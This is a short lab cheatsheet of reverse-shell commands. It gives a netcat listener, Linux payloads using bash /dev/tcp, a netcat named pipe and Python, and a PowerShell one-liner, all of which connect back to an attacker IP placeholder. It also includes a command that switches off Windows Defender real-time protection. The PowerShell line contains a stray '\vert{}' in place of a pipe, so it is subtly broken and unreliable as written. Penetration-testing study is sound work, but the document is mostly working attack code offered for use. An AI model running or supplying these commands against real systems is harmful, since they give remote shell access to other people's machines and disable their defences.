# Reverse Shells — Quick Command Cheatsheet

## Quick Placeholder Guide (Change these values for your lab)
* **`<KALI_IP>`**: Your Kali VPN IP address (check with `ip a show tun0`).
* **`<PORT>`**: The port number your Kali listener is waiting on (e.g., `4444`, `9001`, or `443`).

---

## 1. How a Reverse Shell Works
* **Attacker (Kali = Server):** Opens a port and waits (listens) for a connection.
* **Target (Victim = Client):** Runs a payload that connects **outbound** back to your Kali IP and port.
* **Why Use It?** Firewalls typically block unknown incoming connections (Bind Shells), but usually allow **outbound connections** on common ports like **`443` (HTTPS)**, **`80` (HTTP)**, or **`53` (DNS)**.

---

## 2. Step 1: Start Listener on Kali (Run First)
* **Standard Port (e.g., 4444):**
  ```bash
  nc -lvnp <PORT>
  ```
* **Common Firewall-Friendly Port (`443` or `80` — requires `sudo`):**
  ```bash
  sudo nc -lvnp 443
  ```

---

## 3. Step 2: Linux Reverse Shell Payloads (Run on Target)

### A. Bash `/dev/tcp` (Most Common on Linux)
```bash
bash -c 'bash -i >& /dev/tcp/<KALI_IP>/<PORT> 0>&1'
```

### B. Netcat (`nc`) with Named Pipe (`mkfifo`)
Use when `/dev/tcp` is unavailable and Netcat does not support `-e`:
```bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <KALI_IP> <PORT> > /tmp/f
```

### C. Python 3 Reverse Shell
Use when Bash `/dev/tcp` fails and Python 3 is installed:
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<KALI_IP>",<PORT>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'
```

---

## 4. Step 3: Windows Reverse Shell Payloads (Run on Target)

### A. Native PowerShell One-Liner (Living Off The Land)
```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<KALI_IP>',<PORT>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i =$stream.Read($bytes, 0,$bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 \vert{} Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

### B. Lab Testing Tip (Windows Defender Block)
* Unencoded PowerShell reverse shells are usually blocked by Windows Defender (`ScriptContainedMaliciousContent`).
* **For Lab Practice Only (Admin PowerShell):**
  ```powershell
  Set-MpPreference -DisableRealtimeMonitoring $true
  ```
